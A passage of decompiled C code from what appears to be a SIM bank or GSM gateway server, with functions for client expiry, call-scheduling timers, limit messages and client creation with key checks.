      logsyserr(0,"send_ctl_msg","svr.c",700);
      local_18[0xe] = local_18[0xe] + -1;
      if (local_18[0xe] < 1) {
        reopen_sock(local_18);
      }
    }
    else {
      local_18[0xe] = 0x32;
    }
    rsmsg_create(local_18,param_1,&local_98,local_14,param_5);
  }
  return;
}



/* FUNCTION send_limit_time @ 08057f80 */

void send_limit_time(undefined4 *param_1,undefined2 param_2,undefined4 param_3,undefined4 param_4,
                    undefined4 param_5,undefined4 param_6,undefined4 param_7,undefined4 param_8,
                    undefined4 param_9,undefined4 param_10,undefined4 param_11)

{
  ssize_t sVar1;
  undefined4 local_94;
  undefined4 local_90;
  undefined2 local_8c;
  undefined4 local_88;
  undefined4 local_84;
  undefined4 local_80;
  undefined4 local_7c;
  undefined4 local_78;
  undefined4 local_74;
  undefined4 local_70;
  undefined4 local_6c;
  int *local_14;
  undefined4 local_10;
  
  memset(&local_94,0,0x80);
  local_94 = 0x43215678;
  local_90 = param_1[7];
  local_88 = param_3;
  local_84 = param_4;
  local_80 = param_5;
  local_7c = param_6;
  local_78 = param_7;
  local_74 = param_8;
  local_70 = param_9;
  local_6c = param_10;
  local_10 = 0x2c;
  local_14 = (int *)*param_1;
  local_8c = param_2;
  if (param_1[0xc] == 1) {
    sVar1 = send(param_1[0xd],&local_94,0x2c,0x40);
    if (sVar1 < 0) {
      logsyserr(0,"send_limit_time","svr.c",0x2e0);
      cli_expiry(param_1);
    }
  }
  else {
    sVar1 = sendto(*local_14,&local_94,0x2c,0x40,(sockaddr *)(param_1 + 0xe),param_1[0x12]);
    if (sVar1 < 0) {
      logsyserr(0,"send_limit_time","svr.c",0x2e7);
      local_14[0xe] = local_14[0xe] + -1;
      if (local_14[0xe] < 1) {
        reopen_sock(local_14);
      }
    }
    else {
      local_14[0xe] = 0x32;
    }
    rsmsg_create(local_14,param_1,&local_94,local_10,param_11);
  }
  return;
}



/* FUNCTION pre_partner_clear @ 080581bb */

void pre_partner_clear(int param_1,int param_2)

{
  int iVar1;
  int local_c;
  
  for (local_c = datalist_first(*(undefined4 *)(param_1 + 0x20)); local_c != 0;
      local_c = datalist_next(local_c)) {
    iVar1 = datalist_itdata(local_c);
    if ((*(short *)(iVar1 + 0x20) == *(short *)(param_2 + 0x20)) &&
       (*(int *)(iVar1 + 0x58) == param_2)) {
      *(undefined4 *)(iVar1 + 0x58) = 0;
    }
  }
  return;
}



/* FUNCTION client_expiry @ 08058220 */

void client_expiry(undefined4 *param_1)

{
  int iVar1;
  
  if ((*(char *)((int)param_1 + 0x26) == '\x01') && (*(char *)(param_1 + 0x24) == '\x03')) {
    iVar1 = get_dev(*param_1,param_1[7],1);
    if (*(int *)(iVar1 + 0x2c) != 0) {
      free(*(void **)(iVar1 + 0x2c));
    }
    *(undefined4 *)(iVar1 + 0x2c) = 0;
  }
  cli_expiry(param_1);
  return;
}



/* FUNCTION cli_expiry @ 08058296 */

void cli_expiry(int *param_1)

{
  int iVar1;
  int iVar2;
  int iVar3;
  int local_50;
  int local_4c;
  int local_44;
  int local_40;
  int local_38;
  int local_34;
  int local_2c;
  int local_28;
  int local_20;
  int local_1c;
  undefined4 local_18;
  
  iVar1 = *param_1;
  iVar2 = param_1[0x15];
  iVar3 = get_group_by_id((short)param_1[8]);
  if ((param_1[0xc] == 1) && (param_1[0xb] == 0)) {
    unregister_sock(param_1[0xd],param_1,cli_tcp_callback);
    close(param_1[0xd]);
    free(param_1);
  }
  else {
    if (iVar3 != 0) {
      if (*(char *)((int)param_1 + 0x26) == '\x01') {
        *(int *)(iVar3 + 0x30) = *(int *)(iVar3 + 0x30) + -1;
      }
      else {
        *(int *)(iVar3 + 0x34) = *(int *)(iVar3 + 0x34) + -1;
      }
      if (*(int *)(iVar3 + 0x30) < 0) {
        *(undefined4 *)(iVar3 + 0x30) = 0;
      }
      if (*(int *)(iVar3 + 0x34) < 0) {
        *(undefined4 *)(iVar3 + 0x34) = 0;
      }
    }
    dlog(0,"cli_expiry","svr.c",799,"cli %d expiry",param_1[7]);
    if (*(char *)((int)param_1 + 0x26) == '\x02') {
      local_50 = param_1[7];
    }
    else {
      local_50 = 0;
    }
    if (*(char *)((int)param_1 + 0x26) == '\x01') {
      local_4c = param_1[7];
    }
    else {
      local_4c = 0;
    }
    send_sys_state(*(undefined4 *)(iVar1 + 0x2c),(short)param_1[8],local_4c,local_50,"cli expiry");
    if (iVar2 == 0) {
      if (*(char *)((int)param_1 + 0x26) == '\x01') {
        pre_partner_clear(iVar1,param_1);
      }
    }
    else {
      if (*(char *)(iVar2 + 0x26) == '\x02') {
        send_dev_state(*(undefined4 *)(iVar1 + 0x2c),*(undefined4 *)(iVar2 + 0x1c),
                       *(undefined1 *)(iVar2 + 0x26),0x1e);
        send_dev_state(*(undefined4 *)(iVar1 + 0x2c),*(undefined4 *)(iVar2 + 0x1c),
                       *(undefined1 *)(iVar2 + 0x26),0x14);
        if (local_scheduler != 0) {
          set_module_state(*(undefined4 *)(iVar2 + 0x1c),"Offline");
        }
        *(undefined1 *)(iVar2 + 0x27) = 0x14;
        *(undefined4 *)(iVar2 + 0x68) = 0x1e;
        *(undefined4 *)(iVar2 + 0x58) = 0;
      }
      if (*(char *)((int)param_1 + 0x26) == '\x01') {
        local_44 = *(int *)(iVar2 + 0x1c);
      }
      else {
        local_44 = param_1[7];
      }
      if (*(char *)((int)param_1 + 0x26) == '\x01') {
        local_40 = param_1[7];
      }
      else {
        local_40 = *(int *)(iVar2 + 0x1c);
      }
      send_sys_state(*(undefined4 *)(iVar1 + 0x2c),(short)param_1[8],local_40,local_44,"operator ");
      if (*(char *)((int)param_1 + 0x26) == '\x01') {
        local_38 = *(int *)(iVar2 + 0x1c);
      }
      else {
        local_38 = param_1[7];
      }
      if (*(char *)((int)param_1 + 0x26) == '\x01') {
        local_34 = param_1[7];
      }
      else {
        local_34 = *(int *)(iVar2 + 0x1c);
      }
      send_sys_state(*(undefined4 *)(iVar1 + 0x2c),(short)param_1[8],local_34,local_38,"CSQ 0");
      if (*(char *)((int)param_1 + 0x26) == '\x01') {
        local_2c = *(int *)(iVar2 + 0x1c);
      }
      else {
        local_2c = param_1[7];
      }
      if (*(char *)((int)param_1 + 0x26) == '\x01') {
        local_28 = param_1[7];
      }
      else {
        local_28 = *(int *)(iVar2 + 0x1c);
      }
      send_sys_state(*(undefined4 *)(iVar1 + 0x2c),(short)param_1[8],local_28,local_2c,
                     "channel unbind");
      if (*(char *)((int)param_1 + 0x26) == '\x01') {
        local_20 = *(int *)(iVar2 + 0x1c);
      }
      else {
        local_20 = param_1[7];
      }
      if (*(char *)((int)param_1 + 0x26) == '\x01') {
        local_1c = param_1[7];
      }
      else {
        local_1c = *(int *)(iVar2 + 0x1c);
      }
      send_sys_state(*(undefined4 *)(iVar1 + 0x2c),(short)param_1[8],local_1c,local_20,"call done:0"
                    );
      if (*(char *)(iVar2 + 0x26) == '\x01') {
        *(undefined2 *)(iVar2 + 0x88) = 0;
      }
      *(undefined4 *)(iVar2 + 0x5c) = 0;
      *(undefined4 *)(iVar2 + 0x54) = 0;
    }
    if (*(char *)((int)param_1 + 0x26) == '\x02') {
      send_dev_state(*(undefined4 *)(iVar1 + 0x2c),param_1[7],*(undefined1 *)((int)param_1 + 0x26),
                     0x1e);
      send_dev_state(*(undefined4 *)(iVar1 + 0x2c),param_1[7],*(undefined1 *)((int)param_1 + 0x26),
                     0x14);
      if (local_scheduler != 0) {
        set_module_state(param_1[7],"Offline");
      }
    }
    send_dev_state(*(undefined4 *)(iVar1 + 0x2c),param_1[7],*(undefined1 *)((int)param_1 + 0x26),0xc
                  );
    if (*(char *)((int)param_1 + 0x26) == '\x01') {
      local_18 = *(undefined4 *)(iVar1 + 0x1c);
    }
    else {
      local_18 = *(undefined4 *)(iVar1 + 0x20);
    }
    datalist_remove_data(local_18,param_1);
    if (param_1[10] == 0) {
      if ((local_scheduler == 0) || (sche_mode != 1)) {
        scheduler(iVar1);
      }
      else {
        scheduler_fixed(iVar1);
      }
    }
    else {
      scheduler_fixed2(iVar1);
    }
    destroy_timer(param_1[1]);
    destroy_timer(param_1[3]);
    destroy_timer(param_1[4]);
    destroy_timer(param_1[5]);
    destroy_timer(param_1[6]);
    if (param_1[0x20] != 0) {
      destroy_timer(param_1[0x20]);
    }
    if (param_1[0x28] != 0) {
      destroy_timer(param_1[0x28]);
    }
    if (param_1[0x13] != 0) {
      free((void *)param_1[0x13]);
    }
    if (param_1[0x14] != 0) {
      free((void *)param_1[0x14]);
    }
    if (param_1[0xc] == 1) {
      unregister_sock(param_1[0xd],param_1,cli_tcp_callback);
      close(param_1[0xd]);
    }
    free(param_1);
  }
  return;
}



/* FUNCTION mission_expiry @ 08058900 */

void mission_expiry(int *param_1)

{
  int iVar1;
  int iVar2;
  int local_3c;
  int local_38;
  int local_30;
  int local_28;
  int local_20;
  int local_1c;
  
  stop_timer(param_1[3]);
  send_ctl_msg(param_1,0x29,0,0,1);
  if (*(char *)((int)param_1 + 0x27) == '\x15') {
    set_timer_interval(param_1[3],10000);
    start_timer(param_1[3],0xffffffff);
  }
  else {
    iVar1 = param_1[0x15];
    iVar2 = get_group_by_id((short)param_1[8]);
    if (iVar1 != 0) {
      send_dev_state(*(undefined4 *)(*param_1 + 0x2c),param_1[7],
                     *(undefined1 *)((int)param_1 + 0x26),0x1e);
      send_dev_state(*(undefined4 *)(*param_1 + 0x2c),param_1[7],
                     *(undefined1 *)((int)param_1 + 0x26),0x14);
      if (*(char *)((int)param_1 + 0x26) == '\x01') {
        local_3c = *(int *)(iVar1 + 0x1c);
      }
      else {
        local_3c = param_1[7];
      }
      if (*(char *)((int)param_1 + 0x26) == '\x01') {
        local_38 = param_1[7];
      }
      else {
        local_38 = *(int *)(iVar1 + 0x1c);
      }
      send_sys_state(*(undefined4 *)(*param_1 + 0x2c),(short)param_1[8],local_38,local_3c,
                     "channel unbind");
      if (*(char *)((int)param_1 + 0x26) == '\x01') {
        local_30 = *(int *)(iVar1 + 0x1c);
      }
      else {
        local_30 = param_1[7];
      }
      send_sys_state(*(undefined4 *)(*param_1 + 0x2c),(short)param_1[8],0,local_30,"operator ");
      if (*(char *)((int)param_1 + 0x26) == '\x01') {
        local_28 = *(int *)(iVar1 + 0x1c);
      }
      else {
        local_28 = param_1[7];
      }
      send_sys_state(*(undefined4 *)(*param_1 + 0x2c),(short)param_1[8],0,local_28,"CSQ 0");
      if (*(char *)((int)param_1 + 0x26) == '\x01') {
        local_20 = *(int *)(iVar1 + 0x1c);
      }
      else {
        local_20 = param_1[7];
      }
      send_sys_state(*(undefined4 *)(*param_1 + 0x2c),(short)param_1[8],0,local_20,"call done:0");
      *(undefined4 *)(iVar1 + 0x5c) = 1;
      send_sys_state(*(undefined4 *)(*param_1 + 0x2c),(short)param_1[8],
                     *(undefined4 *)(iVar1 + 0x1c),0,"SIM sleep 1");
      if (param_1[0x19] < 0xea61) {
        local_1c = 60000;
      }
      else {
        local_1c = param_1[0x19] + -60000;
      }
      set_timer_interval(*(undefined4 *)(iVar1 + 0x18),local_1c);
      start_timer(*(undefined4 *)(iVar1 + 0x18),0xffffffff);
      *(undefined4 *)(iVar1 + 0x54) = 0;
    }
    param_1[0x15] = 0;
    param_1[0x17] = 1;
    *(undefined1 *)((int)param_1 + 0x27) = 0x14;
    param_1[0x1a] = 0x1e;
    start_timer(param_1[6],0xffffffff);
    *(int *)(iVar2 + 0x38) = *(int *)(iVar2 + 0x38) + 1;
    dlog(0,"mission_expiry","svr.c",0x371,"cli %d mission exp!",param_1[7]);
  }
  return;
}



/* FUNCTION set_timer_interval @ 08058cac */

void set_timer_interval(undefined4 *param_1,undefined4 param_2)

{
  *param_1 = param_2;
  return;
}



/* FUNCTION mission_expiry2 @ 08058cb9 */

void mission_expiry2(int *param_1)

{
  int iVar1;
  int local_34;
  int local_30;
  int local_28;
  int local_20;
  int local_18;
  
  stop_timer(param_1[4]);
  send_ctl_msg(param_1,0x29,0,0,1);
  if (*(char *)((int)param_1 + 0x27) == '\x15') {
    start_timer(param_1[4],0xffffffff);
  }
  else {
    iVar1 = param_1[0x15];
    if (iVar1 != 0) {
      send_dev_state(*(undefined4 *)(*param_1 + 0x2c),param_1[7],
                     *(undefined1 *)((int)param_1 + 0x26),0x1e);
      send_dev_state(*(undefined4 *)(*param_1 + 0x2c),param_1[7],
                     *(undefined1 *)((int)param_1 + 0x26),0x14);
      if (*(char *)((int)param_1 + 0x26) == '\x01') {
        local_34 = *(int *)(iVar1 + 0x1c);
      }
      else {
        local_34 = param_1[7];
      }
      if (*(char *)((int)param_1 + 0x26) == '\x01') {
        local_30 = param_1[7];
      }
      else {
        local_30 = *(int *)(iVar1 + 0x1c);
      }
      send_sys_state(*(undefined4 *)(*param_1 + 0x2c),(short)param_1[8],local_30,local_34,
                     "channel unbind");
      if (*(char *)((int)param_1 + 0x26) == '\x01') {
        local_28 = *(int *)(iVar1 + 0x1c);
      }
      else {
        local_28 = param_1[7];
      }
      send_sys_state(*(undefined4 *)(*param_1 + 0x2c),(short)param_1[8],0,local_28,"operator ");
      if (*(char *)((int)param_1 + 0x26) == '\x01') {
        local_20 = *(int *)(iVar1 + 0x1c);
      }
      else {
        local_20 = param_1[7];
      }
      send_sys_state(*(undefined4 *)(*param_1 + 0x2c),(short)param_1[8],0,local_20,"CSQ 0");
      if (*(char *)((int)param_1 + 0x26) == '\x01') {
        local_18 = *(int *)(iVar1 + 0x1c);
      }
      else {
        local_18 = param_1[7];
      }
      send_sys_state(*(undefined4 *)(*param_1 + 0x2c),(short)param_1[8],0,local_18,"call done:0");
      *(undefined4 *)(iVar1 + 0x54) = 0;
    }
    param_1[0x15] = 0;
    *(undefined1 *)((int)param_1 + 0x27) = 0x14;
    param_1[0x1a] = 0x1e;
    dlog(0,"mission_expiry2","svr.c",0x38a,"cli %d mission exp!",param_1[7]);
  }
  return;
}



/* FUNCTION mission_expiry3 @ 08058f74 */

void mission_expiry3(int *param_1)

{
  int iVar1;
  int iVar2;
  int local_3c;
  int local_38;
  int local_30;
  int local_28;
  int local_20;
  int local_1c;
  
  stop_timer(param_1[5]);
  iVar2 = get_group_by_id((short)param_1[8]);
  if (*(int *)(iVar2 + 0x38) < *(int *)(iVar2 + 0x34) / 2) {
    send_ctl_msg(param_1,0x29,0,0,1);
    if (*(char *)((int)param_1 + 0x27) == '\x15') {
      set_timer_interval(param_1[5],10000);
      start_timer(param_1[5],0xffffffff);
    }
    else {
      iVar1 = param_1[0x15];
      if (iVar1 != 0) {
        send_dev_state(*(undefined4 *)(*param_1 + 0x2c),param_1[7],
                       *(undefined1 *)((int)param_1 + 0x26),0x1e);
        send_dev_state(*(undefined4 *)(*param_1 + 0x2c),param_1[7],
                       *(undefined1 *)((int)param_1 + 0x26),0x14);
        if (*(char *)((int)param_1 + 0x26) == '\x01') {
          local_3c = *(int *)(iVar1 + 0x1c);
        }
        else {
          local_3c = param_1[7];
        }
        if (*(char *)((int)param_1 + 0x26) == '\x01') {
          local_38 = param_1[7];
        }
        else {
          local_38 = *(int *)(iVar1 + 0x1c);
        }
        send_sys_state(*(undefined4 *)(*param_1 + 0x2c),(short)param_1[8],local_38,local_3c,
                       "channel unbind");
        if (*(char *)((int)param_1 + 0x26) == '\x01') {
          local_30 = *(int *)(iVar1 + 0x1c);
        }
        else {
          local_30 = param_1[7];
        }
        send_sys_state(*(undefined4 *)(*param_1 + 0x2c),(short)param_1[8],0,local_30,"operator ");
        if (*(char *)((int)param_1 + 0x26) == '\x01') {
          local_28 = *(int *)(iVar1 + 0x1c);
        }
        else {
          local_28 = param_1[7];
        }
        send_sys_state(*(undefined4 *)(*param_1 + 0x2c),(short)param_1[8],0,local_28,"CSQ 0");
        if (*(char *)((int)param_1 + 0x26) == '\x01') {
          local_20 = *(int *)(iVar1 + 0x1c);
        }
        else {
          local_20 = param_1[7];
        }
        send_sys_state(*(undefined4 *)(*param_1 + 0x2c),(short)param_1[8],0,local_20,"call done:0");
        *(undefined4 *)(iVar1 + 0x5c) = 1;
        send_sys_state(*(undefined4 *)(*param_1 + 0x2c),(short)param_1[8],
                       *(undefined4 *)(iVar1 + 0x1c),0,"SIM sleep 1");
        if (param_1[0x19] < 0xea61) {
          local_1c = 60000;
        }
        else {
          local_1c = param_1[0x19] + -60000;
        }
        set_timer_interval(*(undefined4 *)(iVar1 + 0x18),local_1c);
        start_timer(*(undefined4 *)(iVar1 + 0x18),0xffffffff);
        *(undefined4 *)(iVar1 + 0x54) = 0;
      }
      param_1[0x15] = 0;
      param_1[0x17] = 1;
      *(undefined1 *)((int)param_1 + 0x27) = 0x14;
      param_1[0x1a] = 0x1e;
      start_timer(param_1[6],0xffffffff);
      *(int *)(iVar2 + 0x38) = *(int *)(iVar2 + 0x38) + 1;
      dlog(0,"mission_expiry3","svr.c",0x3af,"cli %d mission exp!",param_1[7]);
    }
  }
  else {
    set_timer_interval(param_1[3],300000);
    start_timer(param_1[3],0xffffffff);
  }
  return;
}



/* FUNCTION sleeping_expiry @ 0805936b */

void sleeping_expiry(int *param_1)

{
  stop_timer(param_1[6]);
  param_1[0x17] = 0;
  if (*(char *)((int)param_1 + 0x26) == '\x02') {
    dlog(0,"sleeping_expiry","svr.c",0x3be,"Module cli %d sleeping expiry!",param_1[7]);
    scheduler(*param_1);
  }
  else {
    dlog(0,"sleeping_expiry","svr.c",0x3c2,"SIM cli %d sleeping expiry!",param_1[7]);
    send_sys_state(*(undefined4 *)(*param_1 + 0x2c),(short)param_1[8],param_1[7],0,"SIM sleep 0");
    scheduler(*param_1);
  }
  return;
}



/* FUNCTION cli_schedule_update @ 0805945c */

void cli_schedule_update(int *param_1)

{
  int iVar1;
  int iVar2;
  int local_3c;
  int local_38;
  int local_34;
  int local_2c;
  int local_28;
  int local_24;
  
  stop_timer(param_1[0x20]);
  sim_sch_set(param_1,1);
  if (((char)param_1[0x1f] == '\0') && (param_1[0x15] != 0)) {
    mission_expiry(param_1[0x15]);
  }
  if ((char)param_1[0x1f] != '\0') {
    if (param_1[0x15] == 0) {
      iVar1 = *param_1;
      if (param_1[0x21] == 0) {
        if (param_1[0x1b] == -1) {
          local_24 = -1;
        }
        else {
          local_24 = param_1[0x1b] / 0x3c;
        }
        send_dev_called_time
                  (*(undefined4 *)(iVar1 + 0x2c),param_1[7],local_24,0xffffffff,0xffffffff,0,0,0);
      }
      else {
        if (*(int *)(param_1[0x21] + 0x14) == -1) {
          local_2c = -1;
        }
        else {
          local_2c = *(int *)(param_1[0x21] + 0x14) / 0x3c;
        }
        if (param_1[0x1b] == -1) {
          local_28 = -1;
        }
        else {
          local_28 = param_1[0x1b] / 0x3c;
        }
        send_dev_called_time
                  (*(undefined4 *)(iVar1 + 0x2c),param_1[7],local_28,local_2c,
                   *(undefined4 *)(param_1[0x21] + 0x18),0,0,0);
      }
      if (param_1[10] == 0) {
        if ((local_scheduler == 0) || (sche_mode != 1)) {
          scheduler(iVar1);
        }
        else {
          scheduler_fixed(iVar1);
        }
      }
      else {
        scheduler_fixed2(iVar1);
      }
    }
    else {
      iVar1 = param_1[0x15];
      iVar2 = *param_1;
      if (param_1[0x21] == 0) {
        dlog(0,"cli_schedule_update","svr.c",0x3d7,
             "cli%d sch_rm_time=%d sch_rm_count=%d no_ring_limit=%d no_answer_limit=%d short_call_limit=%d short_time=%d"
             ,param_1[7],0xffffffff,0xffffffff,(int)(char)param_1[0x1d],
             (int)*(char *)((int)param_1 + 0x75),(int)*(char *)((int)param_1 + 0x76),
             (int)*(char *)((int)param_1 + 0x77));
        send_limit_time(iVar1,0x2d,param_1[0x1b],param_1[0x1c],0xffffffff,0xffffffff,
                        (int)(char)param_1[0x1d],(int)*(char *)((int)param_1 + 0x75),
                        (int)*(char *)((int)param_1 + 0x76),(int)*(char *)((int)param_1 + 0x77),1);
        if (param_1[0x1b] == -1) {
          local_34 = -1;
        }
        else {
          local_34 = param_1[0x1b] / 0x3c;
        }
        send_dev_called_time
                  (*(undefined4 *)(iVar2 + 0x2c),param_1[7],local_34,0xffffffff,0xffffffff,0,0,0);
      }
      else {
        dlog(0,"cli_schedule_update","svr.c",0x3d2,
             "cli%d sch_limit_time=%d sch_limit_count=%d no_ring_limit=%d no_answer_limit=%d short_call_limit=%d short_time=%d"
             ,param_1[7],*(undefined4 *)(param_1[0x21] + 0x14),*(undefined4 *)(param_1[0x21] + 0x18)
             ,(int)(char)param_1[0x1d],(int)*(char *)((int)param_1 + 0x75),
             (int)*(char *)((int)param_1 + 0x76),(int)*(char *)((int)param_1 + 0x77));
        send_limit_time(iVar1,0x2d,param_1[0x1b],param_1[0x1c],*(undefined4 *)(param_1[0x21] + 0x14)
                        ,*(undefined4 *)(param_1[0x21] + 0x18),(int)(char)param_1[0x1d],
                        (int)*(char *)((int)param_1 + 0x75),(int)*(char *)((int)param_1 + 0x76),
                        (int)*(char *)((int)param_1 + 0x77),1);
        if (*(int *)(param_1[0x21] + 0x14) == -1) {
          local_3c = -1;
        }
        else {
          local_3c = *(int *)(param_1[0x21] + 0x14) / 0x3c;
        }
        if (param_1[0x1b] == -1) {
          local_38 = -1;
        }
        else {
          local_38 = param_1[0x1b] / 0x3c;
        }
        send_dev_called_time
                  (*(undefined4 *)(iVar2 + 0x2c),param_1[7],local_38,local_3c,
                   *(undefined4 *)(param_1[0x21] + 0x18),0,0,0);
      }
    }
  }
  return;
}



/* FUNCTION client_create @ 08059a23 */

int * client_create(int param_1,int param_2,char param_3,undefined4 param_4,int *param_5,int param_6
                   ,int param_7,int param_8)

{
  char *pcVar1;
  int iVar2;
  int iVar3;
  int *local_38;
  char *local_2c;
  int local_24;
  int local_20;
  int local_1c;
  
  pcVar1 = (char *)dev_get_key(param_1,param_2,param_3);
  if (pcVar1 == (char *)0x0) {
    local_38 = (int *)0x0;
  }
  else {
    iVar2 = md5cmp(pcVar1,param_4);
    if (iVar2 == 0) {
      local_38 = malloc(0x21c);
      if (local_38 == (int *)0x0) {
        logsyserr(0,"client_create","svr.c",0x3f8);
        local_38 = (int *)0x0;
      }
      else {
        memset(local_38,0,0x21c);
        iVar2 = get_dev(param_1,param_2,param_3);
        if (iVar2 == 0) {
          dlog(0,"client_create","svr.c",0x3ff,"no dev matched! id=%d type=%d",param_2,param_3);
          free(local_38);
          local_38 = (int *)0x0;
        }
        else {
          iVar3 = get_group_by_id(*(undefined2 *)(iVar2 + 10));
          if (iVar3 != 0) {
            if (param_3 == '\x01') {
              *(int *)(iVar3 + 0x30) = *(int *)(iVar3 + 0x30) + 1;
            }
            else {
              *(int *)(iVar3 + 0x34) = *(int *)(iVar3 + 0x34) + 1;
            }
          }
          *(undefined2 *)(local_38 + 8) = *(undefined2 *)(iVar2 + 10);
          *(undefined2 *)((int)local_38 + 0x22) = *(undefined2 *)(iVar2 + 8);
          *(undefined2 *)(local_38 + 9) = *(undefined2 *)(iVar2 + 0xc);
          local_38[10] = *(int *)(iVar2 + 0x14);
          local_38[7] = param_2;
          *local_38 = param_1;
          *(char *)((int)local_38 + 0x26) = param_3;
          pcVar1 = strdup(pcVar1);
          local_38[0x13] = (int)pcVar1;
          *(char *)(local_38 + 0x24) = (char)*(undefined4 *)(iVar2 + 0x1c);
          if (*(char *)((int)local_38 + 0x26) == '\x01') {
            if (*(int *)(iVar2 + 0x2c) == 0) {
              if ((*(int *)(iVar2 + 0x2c) == 0) && ((char)local_38[0x24] == '\x03')) {
                set_random_imei(param_1,local_38);
              }
            }
            else {
              pcVar1 = strdup(*(char **)(iVar2 + 0x2c));
              local_38[0x14] = (int)pcVar1;
            }
            if (*(int *)(iVar2 + 0x30) != 0) {
              pcVar1 = strdup(*(char **)(iVar2 + 0x30));
              local_38[0x26] = (int)pcVar1;
            }
            local_38[0x1b] = *(int *)(iVar2 + 0x20);
            local_38[0x1c] = *(int *)(iVar2 + 0x24);
            *(undefined1 *)(local_38 + 0x1d) = *(undefined1 *)(iVar2 + 0x18);
            *(undefined1 *)((int)local_38 + 0x75) = *(undefined1 *)(iVar2 + 0x19);
            *(undefined1 *)((int)local_38 + 0x76) = *(undefined1 *)(iVar2 + 0x1a);
            *(undefined1 *)((int)local_38 + 0x77) = *(undefined1 *)(iVar2 + 0x1b);
            iVar3 = sim_min_binding_in_group(param_1,(short)local_38[8]);
            local_38[0x23] = iVar3 + 1;
            auto_reset_sim_binding_count(param_1,(short)local_38[8]);
          }
          *(undefined1 *)((int)local_38 + 0x27) = 0x14;
          local_38[0x1a] = 0x1e;
          local_38[0xc] = param_7;
          if (param_7 == 1) {
            local_38[0xd] = param_8;
            iVar3 = _create_timer(35000,local_38,cli_expiry,"cli_expiry");
            local_38[1] = iVar3;
          }
          else {
            local_38[0xe] = *param_5;
            local_38[0xf] = param_5[1];
            local_38[0x10] = param_5[2];
            local_38[0x11] = param_5[3];
            local_38[0x12] = param_6;
            iVar3 = _create_timer(300000,local_38,client_expiry,"client_expiry");
            local_38[1] = iVar3;
          }
          start_timer(local_38[1],0xffffffff);
          iVar3 = _create_timer(10000,local_38,mission_expiry,"mission_expiry");
          local_38[3] = iVar3;
          iVar3 = _create_timer(10000,local_38,mission_expiry2,"mission_expiry2");
          local_38[4] = iVar3;
          iVar3 = _create_timer(10000,local_38,mission_expiry3,"mission_expiry3");
          local_38[5] = iVar3;
          iVar3 = _create_timer(300000,local_38,sleeping_expiry,"sleeping_expiry");
          local_38[6] = iVar3;
          send_dev_state(*(undefined4 *)(param_1 + 0x2c),local_38[7],
                         *(undefined1 *)((int)local_38 + 0x26),0xb);
          if (param_3 == '\x02') {
            send_dev_state(*(undefined4 *)(param_1 + 0x2c),local_38[7],
                           *(undefined1 *)((int)local_38 + 0x26),0x14);
            send_dev_state(*(undefined4 *)(param_1 + 0x2c),local_38[7],
                           *(undefined1 *)((int)local_38 + 0x26),0x1e);
            if (local_scheduler != 0) {
              set_module_state(local_38[7],"Logout");
            }
          }
          if (*(char *)((int)local_38 + 0x26) == '\x01') {
            local_2c = "SIM";
          }
          else {
            local_2c = "Module";
          }
          dlog(0,"client_create","svr.c",0x435,"cli gid=%d id=%d type=%s key=%s imei_type=%d",
               (short)local_38[8],local_38[7],local_2c,local_38[0x13],(char)local_38[0x24]);
          if (param_3 == '\x01') {
            iVar3 = _create_timer(1000,local_38,cli_schedule_update,"cli_schedule_update");
            local_38[0x20] = iVar3;
            local_38[0x1e] = *(int *)(iVar2 + 0x34);
            sim_sch_set(local_38,0);
            if (local_38[0x21] == 0) {
              if (local_38[0x1b] == -1) {
                local_1c = -1;
              }
              else {
                local_1c = local_38[0x1b] / 0x3c;
              }
              send_dev_called_time
                        (*(undefined4 *)(param_1 + 0x2c),local_38[7],local_1c,0xffffffff,0xffffffff,
                         0,0,0);
            }
            else {
              if (*(int *)(local_38[0x21] + 0x1c) == -1) {
                local_24 = -1;
              }
              else {
                local_24 = *(int *)(local_38[0x21] + 0x1c) / 0x3c;
              }
              if (local_38[0x1b] == -1) {
                local_20 = -1;
              }
              else {
                local_20 = local_38[0x1b] / 0x3c;
              }
              send_dev_called_time
                        (*(undefined4 *)(param_1 + 0x2c),local_38[7],local_20,local_24,
                         *(undefined4 *)(local_38[0x21] + 0x20),0,0,0);
            }
          }
        }
      }
    }
    else {
      local_38 = (int *)0x0;
    }
  }
  return local_38;
}



/* FUNCTION client_create_null @ 0805a194 */

undefined4 * client_create_null(undefined4 param_1,undefined4 param_2,undefined4 param_3)

{
  undefined4 *local_18;
  
  local_18 = malloc(0x21c);
  if (local_18 == (undefined4 *)0x0) {
    logsyserr(0,"client_create_null","svr.c",1099);
    local_18 = (undefined4 *)0x0;
  }
  else {
    memset(local_18,0,0x21c);
    local_18[0xc] = param_2;
    local_18[0xd] = param_3;
    *local_18 = param_1;
  }
  return local_18;
}



/* FUNCTION tcp_client_init @ 0805a21f */

undefined4 tcp_client_init(int *param_1,int param_2,char param_3,undefined4 param_4)

{
  int iVar1;
  char *pcVar2;
  int iVar3;
  int iVar4;
  undefined4 local_38;
  char *local_2c;
  int local_24;
  int local_20;
  int local_1c;
  
  iVar1 = *param_1;
  pcVar2 = (char *)dev_get_key(iVar1,param_2,param_3);
  if (pcVar2 == (char *)0x0) {
    cli_expiry(param_1);
    local_38 = 0xffffffff;
  }
  else {
    iVar3 = md5cmp(pcVar2,param_4);
    if (iVar3 == 0) {
      iVar3 = get_dev(iVar1,param_2,param_3);
      if (iVar3 == 0) {
        dlog(0,"tcp_client_init","svr.c",0x46b,"no dev matched! id=%d type=%d",param_2,param_3);
        cli_expiry(param_1);
        local_38 = 0xffffffff;
      }
      else {
        iVar4 = get_group_by_id(*(undefined2 *)(iVar3 + 10));
        if (iVar4 != 0) {
          if (param_3 == '\x01') {
            *(int *)(iVar4 + 0x30) = *(int *)(iVar4 + 0x30) + 1;
          }
          else {
            *(int *)(iVar4 + 0x34) = *(int *)(iVar4 + 0x34) + 1;
          }
        }
        *(undefined2 *)(param_1 + 8) = *(undefined2 *)(iVar3 + 10);
        *(undefined2 *)((int)param_1 + 0x22) = *(undefined2 *)(iVar3 + 8);
        *(undefined2 *)(param_1 + 9) = *(undefined2 *)(iVar3 + 0xc);
        param_1[10] = *(int *)(iVar3 + 0x14);
        param_1[7] = param_2;
        *(char *)((int)param_1 + 0x26) = param_3;
        pcVar2 = strdup(pcVar2);
        param_1[0x13] = (int)pcVar2;
        *(char *)(param_1 + 0x24) = (char)*(undefined4 *)(iVar3 + 0x1c);
        if (*(char *)((int)param_1 + 0x26) == '\x01') {
          if (*(int *)(iVar3 + 0x2c) == 0) {
            if ((*(int *)(iVar3 + 0x2c) == 0) && ((char)param_1[0x24] == '\x03')) {
              set_random_imei(iVar1,param_1);
            }
          }
          else {
            pcVar2 = strdup(*(char **)(iVar3 + 0x2c));
